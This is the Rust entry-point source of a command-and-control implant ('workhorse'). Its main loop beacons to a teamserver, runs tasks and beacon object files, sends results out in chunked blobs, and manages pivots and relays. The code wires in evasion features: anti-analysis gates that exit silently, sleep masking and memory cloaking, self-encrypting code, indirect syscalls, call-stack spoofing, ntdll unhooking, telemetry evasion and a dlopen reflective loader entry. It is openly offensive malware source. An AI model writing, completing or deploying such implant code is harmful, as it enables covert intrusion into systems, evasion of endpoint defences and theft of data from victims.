mod beacon;
mod blobout;
mod bof;
mod bof_job;
mod crashguard;
mod bytecode;
mod capability;
mod carrier;
mod coff;
mod client;
mod config;
mod dnstunnel;
mod drip;
mod envguard;
mod memcloak;
mod memledger;
mod safepoint;
mod dohwire;
mod ghost;
#[cfg(feature = "ghost")]
mod ghost_stub;
mod hbpolicy;
mod noise;
mod pb;
mod pe;
mod pipe;
#[cfg(not(feature = "ghost"))]
mod pivot;
mod proxy;
#[cfg(not(feature = "ghost"))]
mod pty;
#[cfg(not(feature = "ghost"))]
mod relay;
mod runtime;
mod sleepmask;
mod stealth;
mod ratelimit;
mod serverkey;
mod shaping;
#[cfg(windows)]
mod syscalls;
#[cfg(all(windows, target_arch = "x86_64"))]
mod telemetry_evasion;
#[cfg(all(windows, target_arch = "x86_64"))]
mod api_unhook;
mod telemetry;
mod textprotect;
mod tls;
mod wake;
mod wire;
mod ws;

#[cfg(test)]
mod tests;

mod embedded {
    include!(concat!(env!("OUT_DIR"), "/embedded_config.rs"));
}

use std::sync::Arc;
use std::sync::atomic::{AtomicBool, Ordering};
use std::time::{Duration, Instant};

use prost::Message;

use crate::blobout::BlobOutbox;
use crate::client::{Client, ClientError};
use crate::config::ImplantConfig;
#[cfg(not(feature = "ghost"))]
use crate::pivot::PivotManager;
#[cfg(feature = "ghost")]
use crate::ghost_stub::PivotManager;
#[cfg(not(feature = "ghost"))]
use crate::relay::RelayManager;
#[cfg(feature = "ghost")]
use crate::ghost_stub::RelayManager;
use crate::runtime::{AcceptOutcome, TaskRuntime};
use crate::telemetry::{build_telemetry_frame, TelemetrySnapshot, TELEMETRY_INTERVAL_SECS};

fn mutation_active() -> bool {
    !embedded::MUTATION_SALT.is_empty() || embedded::MUTATION_LEVEL != 0
}

pub fn mutation_fingerprint_for(salt: &str, level: u32) -> String {
    use sha2::{Digest, Sha256};
    let mut h = Sha256::new();
    h.update(salt.as_bytes());
    h.update([0u8]);
    h.update(level.to_string().as_bytes());
    h.update([0u8]);
    h.update(b"rust");
    hex::encode(&h.finalize()[..8])
}

pub fn mutation_summary() -> String {
    if !mutation_active() {
        return "L0".into();
    }
    format!(
        "L{}/{}",
        embedded::MUTATION_LEVEL,
        mutation_fingerprint_for(embedded::MUTATION_SALT, embedded::MUTATION_LEVEL)
    )
}

pub fn agent_version() -> String {
    let base = "workhorse/0.1.0-m5";
    if !mutation_active() {
        base.to_string()
    } else {
        format!(
            "{base}+{}.{}",
            embedded::MUTATION_LEVEL,
            mutation_fingerprint_for(embedded::MUTATION_SALT, embedded::MUTATION_LEVEL)
        )
    }
}

fn parse_args() -> (Option<String>, bool) {
    let mut config_path = None;
    let mut self_test = false;
    let mut args = std::env::args().skip(1);
    while let Some(arg) = args.next() {
        match arg.as_str() {
            "-config" | "--config" => config_path = args.next(),
            "-self-test" | "--self-test" => self_test = true,
            "-h" | "--help" => {
                println!("workhorse-rs: -config <path> | -self-test");
                std::process::exit(0);
            }
            _ => {}
        }
    }
    (config_path, self_test)
}

async fn run_self_test(cfg: &ImplantConfig) -> Result<(), String> {
    if embedded::LAB_FAULT == "crash" {
        panic!("simulated over-mutation crash in self-test");
    }
    let _ = cfg.keys()?;
    for cap in ["linux.whoami", "linux.hostname"] {
        let res = capability::execute(cap, b"{}").await.map_err(|e| format!("{cap}: {}", e.detail))?;
        if res.payload.is_empty() {
            return Err(format!("{cap} returned empty payload"));
        }
    }
    Ok(())
}

fn frame_type(frame: &pb::Frame) -> i32 {
    frame.header.as_ref().map(|h| h.r#type).unwrap_or(0)
}

/// Routes one finished result either inline (small payloads) or into the
/// chunked blob outbox (payloads over the blob threshold), mirroring Go's
/// queueResult. The result stays in the runtime ring for duplicate dispatch.
fn enqueue_result(blob: &mut BlobOutbox, pending: &mut Vec<pb::TaskResult>, res: pb::TaskResult) {
    if blob.should_stream(res.payload.len()) {
        eprintln!(
            "task result queued for blob transfer task_id={} bytes={}",
            res.task_id,
            res.payload.len()
        );
        blob.enqueue(res);
        return;
    }
    pending.push(res);
}

fn handle_frame(
    client: &mut Client,
    rt: &mut TaskRuntime,
    blob: &mut BlobOutbox,
    pivots: &Arc<PivotManager>,
    relays: &Arc<RelayManager>,
    frame: pb::Frame,
    pending_results: &mut Vec<pb::TaskResult>,
    pending_controls: &mut Vec<pb::ControlMessage>,
) {
    let ftype = frame_type(&frame);
    if ftype == pb::FrameType::Pivot as i32 {
        pivots.handle_frame(frame);
        return;
    }
    if ftype == pb::FrameType::Relay as i32 {
        relays.handle_frame(frame);
        return;
    }
    if ftype == pb::FrameType::Control as i32 {
        let Ok(cm) = pb::ControlMessage::decode(frame.payload.as_slice()) else {
            eprintln!("bad control frame");
            return;
        };
        if let Some(pb::control_message::Body::BlobInitAck(ack)) = cm.body.as_ref() {
            if !ack.oob_endpoint.is_empty() {
                eprintln!(
                    "blob oob handoff offered transfer_id={} chunks={} chunk_size={}",
                    ack.transfer_id, ack.oob_chunk_count, ack.oob_chunk_size
                );
            }
        }
        blob.handle_control(&cm);
        match cm.body {
            Some(pb::control_message::Body::UpdateEndpoints(upd)) => {
                client.set_endpoints(&upd.endpoints);
                eprintln!("endpoints updated count={} generation={}", upd.endpoints.len(), upd.rollout_generation);
            }
            Some(pb::control_message::Body::HeartbeatPolicy(hp)) => match client.apply_heartbeat_policy(&hp) {
                Ok(()) => eprintln!(
                    "heartbeat policy applied sleep_sec={} jitter_pct={} long_tail_pct={} work_window={:?}",
                    client.sleep_sec, client.jitter_pct, client.long_tail_pct, client.work_window
                ),
                Err(e) => eprintln!("heartbeat policy rejected: {e}"),
            },
            Some(pb::control_message::Body::KeyEpochNotice(kn)) => {
                if kn.key_epoch > client.epoch {
                    client.rekey_to = kn.key_epoch;
                    eprintln!("server requested transport rekey target_epoch={}", client.rekey_to);
                }
            }
            Some(pb::control_message::Body::ServerKeyUpdate(su)) => match client.apply_server_key_update(&su) {
                Ok(true) => eprintln!("server key update adopted server_key_epoch={} rekey_target={}", su.epoch, client.rekey_to),
                Ok(false) => {}
                Err(e) => eprintln!("server key update rejected epoch={} err={e}", su.epoch),
            },
            Some(pb::control_message::Body::ShapingDirective(dir)) => {
                if let Some(report) = client.apply_shaping_directive(&dir) {
                    pending_controls.push(report);
                }
            }
            Some(pb::control_message::Body::TrafficPolicy(tp)) => {
                client.blob_kbps = tp.blob_kbps;
                client.tasks_per_min = tp.tasks_per_min;
                blob.set_blob_kbps(tp.blob_kbps);
                rt.set_tasks_per_min(tp.tasks_per_min);
                eprintln!("traffic policy applied blob_kbps={} tasks_per_min={}", client.blob_kbps, client.tasks_per_min);
            }
            Some(pb::control_message::Body::CancelTask(cancel)) => {
                let (cached, reply) = rt.cancel(&cancel.task_id);
                if let Some(res) = cached {
                    enqueue_result(blob, pending_results, res);
                }
                if let Some(tc) = reply {
                    pending_controls.push(pb::ControlMessage { body: Some(pb::control_message::Body::TaskCancelled(tc)) });
                }
            }
            Some(pb::control_message::Body::ProbeTaskState(probe)) => {
                let reply = rt.probe(&probe.task_id);
                pending_controls.push(pb::ControlMessage { body: Some(pb::control_message::Body::TaskStateReply(reply)) });
            }
            _ => {}
        }
        return;
    }
    if ftype != pb::FrameType::Task as i32 {
        return;
    }
    let Ok(dispatch) = pb::TaskDispatch::decode(frame.payload.as_slice()) else {
        eprintln!("bad task dispatch");
        return;
    };
    let id = dispatch.task_id.clone();
    if id.is_empty() {
        return;
    }
    match rt.accept(dispatch) {
        AcceptOutcome::Started => eprintln!("task accepted task_id={id}"),
        AcceptOutcome::Queued => eprintln!("task queued task_id={id}"),
        AcceptOutcome::Duplicate => eprintln!("duplicate task dispatch ignored task_id={id}"),
        AcceptOutcome::Cancelled => eprintln!("task dispatch skipped: cancelled {id}"),
        AcceptOutcome::Cached(res) => enqueue_result(blob, pending_results, res),
        AcceptOutcome::QueueFull(res) => {
            eprintln!("task queue full task_id={id}");
            enqueue_result(blob, pending_results, res);
        }
    }
}

async fn run(mut client: Client, cfg: &ImplantConfig) -> Result<(), String> {
    let (mut rt, mut result_rx, notify) = TaskRuntime::new(cfg.max_concurrent_tasks as usize);
    crate::wake::set_notify(notify.clone());
    let mut blob = BlobOutbox::new();
    let pivots = Arc::new(PivotManager::new());
    #[cfg(not(feature = "ghost"))]
    let relays: Arc<RelayManager> = relay::global().clone();
    #[cfg(feature = "ghost")]
    let relays: Arc<RelayManager> = Arc::new(RelayManager::new());
    let mut pending_results: Vec<pb::TaskResult> = Vec::new();
    let mut pending_controls: Vec<pb::ControlMessage> = Vec::new();
    let stats_start = Instant::now();
    let mut poll_count: u64 = 0;
    let mut next_telemetry_at: Option<Instant> = None;
    let mut bof_jobs_sent: Option<String> = None;
    let mut pending_bof_jobs_sig: Option<String> = None;
    let mut backoff = Duration::from_secs(1);
    let max_backoff = Duration::from_secs(15);
    loop {
        if cfg.kill_date_reached(capability::now_unix()) {
            return Err("implant: kill date reached".into());
        }
        while let Ok(done) = result_rx.try_recv() {
            if let Some(res) = rt.on_completed(done) {
                enqueue_result(&mut blob, &mut pending_results, res);
            }
        }
        if client.session_id.is_empty() {
            match client.handshake(0).await {
                Ok(()) => {
                    backoff = Duration::from_secs(1);
                    // Re-send any async BOF job snapshot after a fresh
                    // handshake so a restarted Teamserver can recover it.
                    bof_jobs_sent = None;
                    eprintln!("session established session_id={} key_epoch={}", client.session_id, client.epoch);
                }
                Err(ClientError::TransportLost) | Err(ClientError::EpochConflict) => {
                    tokio::time::sleep(backoff).await;
                    backoff = (backoff * 2).min(max_backoff);
                    continue;
                }
                Err(e) => {
                    eprintln!("handshake failed: {e} retry_in={}s", backoff.as_secs_f64());
                    tokio::time::sleep(backoff).await;
                    backoff = (backoff * 2).min(max_backoff);
                    continue;
                }
            }
        }
        if client.epoch > 0 && client.rekey_to <= client.epoch && client.should_rekey() {
            client.rekey_to = client.epoch + 1;
        }
        if client.rekey_to > client.epoch {
            let target = client.rekey_to;
            match client.handshake(target).await {
                Ok(()) => {
                    bof_jobs_sent = None;
                    eprintln!(
                        "transport rekeyed session_id={} key_epoch={} server_key_epoch={}",
                        client.session_id, client.epoch, client.server_key_epoch
                    );
                }
                Err(ClientError::EpochConflict) => {
                    eprintln!("rekey epoch conflict; resetting transport");
                    client.reset_transport();
                    rt.abort_all();
                    blob.on_transport_lost();
                    continue;
                }
                Err(e) => {
                    eprintln!("rekey handshake failed target_epoch={target} err={e}");
                    tokio::time::sleep(Duration::from_secs(1)).await;
                    continue;
                }
            }
        }
        let mut poll_resp: Option<pb::FrameBundle> = None;
        let mut probe_poll = false;
        if client.probe_due && client.has_staged_shaping() && !client.candidate_active() {
            if client.begin_probe_attempt() {
                match client.build_poll_bundle(&[], &[], &[]) {
                    Err(e) => {
                        if let Some(report) = client.finish_probe_failure(0, &e.to_string(), "E_PROFILE_BLOCKED") {
                            pending_controls.push(report);
                        }
                        eprintln!("shaping canary probe encode failed; restored baseline: {e}");
                    }
                    Ok(probe_bundle) => match client.poll_probe(&probe_bundle).await {
                        Ok(resp) => {
                            poll_resp = Some(resp);
                            probe_poll = true;
                            poll_count += 1;
                            if let Some(report) = client.probe_success_report(200) {
                                pending_controls.push(report);
                            }
                            eprintln!(
                                "shaping canary probe succeeded profile_version={} rollout_recent={}",
                                client.profile_version, client.rollout_recent()
                            );
                        }
                        Err((status, msg)) => {
                            if let Some(report) = client.finish_probe_failure(status, &msg, "E_PROFILE_BLOCKED") {
                                pending_controls.push(report);
                            }
                            eprintln!("shaping canary probe failed; restored baseline status={status} err={msg}");
                            tokio::time::sleep(Duration::from_millis(150)).await;
                            continue;
                        }
                    },
                }
            }
        }
        if !probe_poll {
            // OOB handoff uploads (if offered by the server) run before the
            // bundle is assembled; Collect then yields pending BLOB_INIT /
            // FRAME_TYPE_BLOB / BLOB_FINALIZE frames and control messages.
            let mut extra_frames: Vec<pb::Frame> = pivots.drain_outbound(32, 256 << 10);
            extra_frames.extend(relays.drain_outbound(32, 256 << 10));
            blob.upload_oob(client.oob_http()).await;
            let (blob_controls, blob_frames) = blob.collect();
            extra_frames.extend(blob_frames);
            let mut controls = pending_controls.clone();
            controls.extend(blob_controls);
            let telemetry_due = next_telemetry_at
                .map(|t| Instant::now() >= t)
                .unwrap_or(true);
            let bof_jobs = crate::bof_job::telemetry_snapshot();
            let bof_sig = if bof_jobs.is_empty() {
                String::new()
            } else {
                serde_json::to_string(&bof_jobs).unwrap_or_default()
            };
            let bof_due = !bof_sig.is_empty() && bof_jobs_sent.as_deref() != Some(bof_sig.as_str());
            pending_bof_jobs_sig = None;
            if telemetry_due || bof_due {
                let (running, queued) = rt.snapshot();
                let (completed, failed) = rt.task_counts();
                let snap = TelemetrySnapshot {
                    uptime_sec: stats_start.elapsed().as_secs() as i64,
                    sleep_sec: client.sleep_sec,
                    jitter_pct: client.jitter_pct,
                    key_epoch: client.epoch,
                    poll_count,
                    tasks_completed: completed,
                    tasks_failed: failed,
                    tasks_running: running,
                    tasks_queued: queued,
                    blob_pending: blob.pending(),
                    pivots_active: pivots.active(),
                    traffic_blob_kbps: if client.blob_kbps > 0 { Some(client.blob_kbps) } else { None },
                    traffic_tasks_per_min: if client.tasks_per_min > 0 { Some(client.tasks_per_min) } else { None },
                    interactive_boost: rt.interactive_boosted() || pivots.pty_active() > 0,
                    bof_jobs: bof_jobs.clone(),
                };
                match build_telemetry_frame(&snap) {
                    Ok(tf) => {
                        extra_frames.push(tf);
                        if bof_due {
                            pending_bof_jobs_sig = Some(bof_sig);
                        }
                    }
                    Err(e) => eprintln!("telemetry frame encode failed: {e}"),
                }
            }
            let bundle = match client.build_poll_bundle(&pending_results, &controls, &extra_frames) {
                Ok(b) => b,
                Err(e) => {
                    eprintln!("build poll bundle failed: {e}");
                    tokio::time::sleep(Duration::from_secs(1)).await;
                    continue;
                }
            };
            match client.poll(&bundle).await {
                Ok(resp) => {
                    pending_results.clear();
                    pending_controls.clear();
                    poll_count += 1;
                    if telemetry_due {
                        next_telemetry_at = Some(Instant::now() + Duration::from_secs(TELEMETRY_INTERVAL_SECS));
                    }
                    if let Some(sig) = pending_bof_jobs_sig.take() {
                        bof_jobs_sent = Some(sig);
                    }
                    poll_resp = Some(resp);
                }
                Err(ClientError::TransportLost) => {
                    if client.candidate_active() {
                        if let Some(report) = client.finish_probe_failure(0, "transport lost", "E_PROFILE_BLOCKED") {
                            pending_controls.push(report);
                        }
                        eprintln!("candidate shaping poll failed; restored baseline");
                        tokio::time::sleep(Duration::from_millis(150)).await;
                        continue;
                    }
                    eprintln!("transport lost; re-handshaking");
                    pivots.close_all();
                    relays.close_all();
                    rt.abort_all();
                    blob.on_transport_lost();
                    client.reset_transport();
                    continue;
                }
                Err(e) => {
                    if client.candidate_active() {
                        if let Some(report) = client.finish_probe_failure(0, &e.to_string(), "E_PROFILE_BLOCKED") {
                            pending_controls.push(report);
                        }
                        eprintln!("candidate shaping poll failed; restored baseline: {e}");
                        tokio::time::sleep(Duration::from_millis(150)).await;
                        continue;
                    }
                    eprintln!("poll failed: {e}");
                    tokio::time::sleep(Duration::from_secs(1)).await;
                    continue;
                }
            }
        }
        if let Some(resp) = poll_resp {
            for frame in resp.frames {
                handle_frame(
                    &mut client,
                    &mut rt,
                    &mut blob,
                    &pivots,
                    &relays,
                    frame,
                    &mut pending_results,
                    &mut pending_controls,
                );
            }
            client.after_poll_control();
        }
        while let Ok(done) = result_rx.try_recv() {
            if let Some(res) = rt.on_completed(done) {
                enqueue_result(&mut blob, &mut pending_results, res);
            }
        }
        let fast = !pending_results.is_empty()
            || !pending_controls.is_empty()
            || blob.pending()
            || pivots.active() > 0
            || pivots.pending()
            || relays.busy();
        let probing = client.probe_due || client.probe_retry_after_report();
        let rolling = (client.candidate_active() || client.has_staged_shaping()) && client.rollout_recent();
        if !fast && !probing && !rolling && !rt.active() {
            // Idle sleep: seal transient key material and cached ring payloads
            // under a pinned ephemeral key for the duration of the sleep.
            let sleep_dur = client.idle_sleep();
            let permit = crate::safepoint::begin_sleep(sleep_dur, false, false);
            let mut guard = match crate::sleepmask::seal_sleep_state(&mut client, &mut rt) {
                Ok(g) => Some(g),
                Err(e) => {
                    eprintln!("sleep mask seal failed: {e}");
                    None
                }
            };
            if permit.is_deep() {
                if let Some(g) = guard.as_mut() {
                    if let Err(e) = g.cloak_for_deep_sleep() {
                        eprintln!("deep sleep cloak failed: {e}");
                    }
                }
            }
            let slept = if permit.is_deep() && crate::textprotect::available() {
                match crate::textprotect::protected_sleep(sleep_dur) {
                    Some(v) => v,
                    None => crate::ghost::sleep_with_guard(sleep_dur, &notify, guard.as_mut(), &mut rt).await,
                }
            } else {
                crate::ghost::sleep_with_guard(sleep_dur, &notify, guard.as_mut(), &mut rt).await
            };
            if let Some(g) = guard.as_mut() {
                if let Err(e) = g.uncloak_deep() {
                    eprintln!("deep sleep uncloak failed: {e}");
                }
                if let Err(e) = g.restore(&mut client, &mut rt) {
                    eprintln!("sleep mask restore failed: {e}");
                    client.reset_transport();
                }
            }
            drop(guard);
            drop(permit);
            if !slept {
                return Ok(());
            }
            continue;
        }
        let delay = if fast {
            Duration::from_millis(50)
        } else if probing {
            Duration::from_millis(25)
        } else if rolling {
            Duration::from_millis(250)
        } else if rt.interactive_boosted() {
            Duration::from_millis(100)
        } else {
            Duration::from_millis(300)
        };
        tokio::select! {
            _ = tokio::time::sleep(delay) => {}
            _ = notify.notified() => {}
        }
    }
}

static LIBRARY_MODE: AtomicBool = AtomicBool::new(false);

pub(crate) fn library_mode() -> bool {
    LIBRARY_MODE.load(Ordering::SeqCst)
}

/// Runs the embedded Workhorse entry point on a Tokio runtime. Used by the
/// normal binary and by the Linux Ghost shared-object core (`ghost_entry`).
pub fn run_embedded() {
    let mut builder = if library_mode() {
        // Loaded shared core: single-thread reactor avoids worker threads
        // executing this DSO while its .text pages are self-encrypted.
        tokio::runtime::Builder::new_current_thread()
    } else {
        tokio::runtime::Builder::new_multi_thread()
    };
    let rt = match builder.enable_all().build() {
        Ok(rt) => rt,
        Err(e) => {
            eprintln!("tokio runtime init failed: {e}");
            std::process::exit(1);
        }
    };
    rt.block_on(async_main());
}

/// Exported entry used when the Linux Ghost Stage-0 loader maps the shared
/// core into its own process via dlopen (same-process ELF reflection).
#[no_mangle]
pub extern "C" fn ghost_entry() -> i32 {
    LIBRARY_MODE.store(true, Ordering::SeqCst);
    run_embedded();
    0
}

async fn async_main() {
    if bof::maybe_run_helper() {
        return;
    }
    let (config_path, self_test) = parse_args();
    let cfg = match ImplantConfig::load(config_path.as_deref()) {
        Ok(c) => c,
        Err(e) => {
            eprintln!("load config failed: {e}");
            std::process::exit(1);
        }
    };
    crate::textprotect::configure(cfg.text_self_encrypt);
    #[cfg(windows)]
    crate::syscalls::configure(cfg.indirect_syscall, cfg.call_stack_spoof);
    if crate::ghost::preflight().is_err() {
        // Ghost environment gate: exit silently as a benign process rather
        // than revealing the C2 configuration or network endpoints.
        return;
    }
    crate::drip::configure(cfg.drip_delay_ms);
    if self_test {
        match run_self_test(&cfg).await {
            Ok(()) => {
                println!(
                    "self-test ok version={} mutation={} listener={}",
                    agent_version(),
                    mutation_summary(),
                    cfg.listener_id
                );
            }
            Err(e) => {
                eprintln!("self-test failed: {e}");
                std::process::exit(1);
            }
        }
        return;
    }
    if crate::envguard::check(cfg.env_guard_mode()).is_err() {
        // Optional anti-analysis gate (off by default): exit silently before
        // the check-in delay or any network activity.
        return;
    }
    if cfg.kill_date_reached(capability::now_unix()) {
        eprintln!("kill date reached");
        std::process::exit(1);
    }
    #[cfg(all(windows, target_arch = "x86_64"))]
    {
        if cfg.api_unhook {
            let _ = crate::api_unhook::apply_ntdll();
        }
        if cfg.telemetry_evasion {
            let _ = crate::telemetry_evasion::apply();
        }
    }
    if !cfg.checkin_delay().is_zero() {
        // Stealth baseline: optional quiet period between process start and
        // the first network handshake. Self-test exits above and kill-date is
        // checked both before and inside the poll loop.
        tokio::time::sleep(cfg.checkin_delay()).await;
    }
    let client = match Client::new(cfg.clone()) {
        Ok(c) => c,
        Err(e) => {
            eprintln!("init client failed: {e}");
            std::process::exit(1);
        }
    };
    match run(client, &cfg).await {
        Ok(()) => {}
        Err(e) => {
            eprintln!("implant exited: {e}");
            std::process::exit(1);
        }
    }
}
